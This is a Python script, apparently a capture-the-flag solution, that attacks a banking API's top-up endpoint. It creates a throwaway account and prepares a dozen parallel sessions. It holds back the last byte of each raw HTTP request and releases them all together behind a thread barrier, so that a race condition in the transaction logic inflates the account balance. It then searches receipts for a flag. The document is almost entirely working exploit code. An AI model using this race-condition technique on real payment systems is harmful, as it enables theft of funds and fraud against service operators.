import json, random, socket, threading, time
from vbclient import VB
HOST="114.130.241.153"; PORT=9802; base="http://%s:%d"%(HOST,PORT)

# one account
boot=VB(base); boot.handshake()
u="sayf%d"%random.randint(100000,999999); em=u+"@t.local"; mob="01"+"".join(random.choice("0123456789") for _ in range(9))
boot.post('register',{'username':u,'email':em,'mobile':mob,'password':'Passw0rd123!'})
boot.post('login',{'email':em,'password':'Passw0rd123!'})
me=boot.get('profile')['profile']
print("start bal", me['balance'])

N=12
sessions=[]
for _ in range(N):
    s=VB(base); s.handshake(); s.post('login',{'email':em,'password':'Passw0rd123!'})
    i=s.post('topup/initialize',{'account_no':me['account_no'],'account_id':me['account_id'],'mobile_no':me['mobile'],'amount':1000,'operator':'NIMBUS'})
    tid=i.get('transaction_id')
    if not tid: continue
    cookie='; '.join('%s=%s'%(c.name,c.value) for c in s.cj)
    body=s.seal({'transaction_id':tid,'recharge_mobile_no':me['mobile']})
    req=("POST /api/topup/execute HTTP/1.1\r\nHost: %s:%d\r\nCookie: %s\r\nContent-Type: text/plain\r\nContent-Length: %d\r\nConnection: close\r\n\r\n"%(HOST,PORT,cookie,len(body)))+body
    sessions.append((s,req.encode()))
print("sessions ready", len(sessions))

socks=[]
for s,req in sessions:
    sk=socket.create_connection((HOST,PORT),timeout=20); sk.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1)
    sk.sendall(req[:-1]); socks.append((sk,req))
time.sleep(0.4)
resp={}
barrier=threading.Barrier(len(socks))
def fire(idx):
    sk,req=socks[idx]; s=sessions[idx][0]
    barrier.wait(); sk.sendall(req[-1:])
    buf=b""
    try:
        while len(buf)<4000:
            c=sk.recv(65535)
            if not c: break
            buf+=c
    except Exception: pass
    try:
        body=buf.split(b"\r\n\r\n",1)[1].decode(errors='replace').strip()
        j=s.open(body) if body[:1]!='{' else json.loads(body)
        resp[idx]=(j.get('status'),j.get('error'))
    except Exception as e: resp[idx]=('ERR',str(e)[:30])
ts=[threading.Thread(target=fire,args=(i,)) for i in range(len(socks))]
for t in ts:t.start()
for t in ts:t.join()
from collections import Counter
print("outcomes",Counter(resp.values()))
fin=boot.get('profile')['profile']['balance']; print("FINAL BAL",fin)
x=boot.post('balance/check',{'account_no':me['account_no']})
print("balance/check:",json.dumps({k:x.get(k) for k in ('ok','balance','flag','error')}))
for t in boot.get('transactions?limit=100').get('transactions',[]):
    r=boot.get('transactions/'+t['transaction_ref']).get('receipt',{})
    if r.get('flag'): print("FLAG>>>",r['flag'])
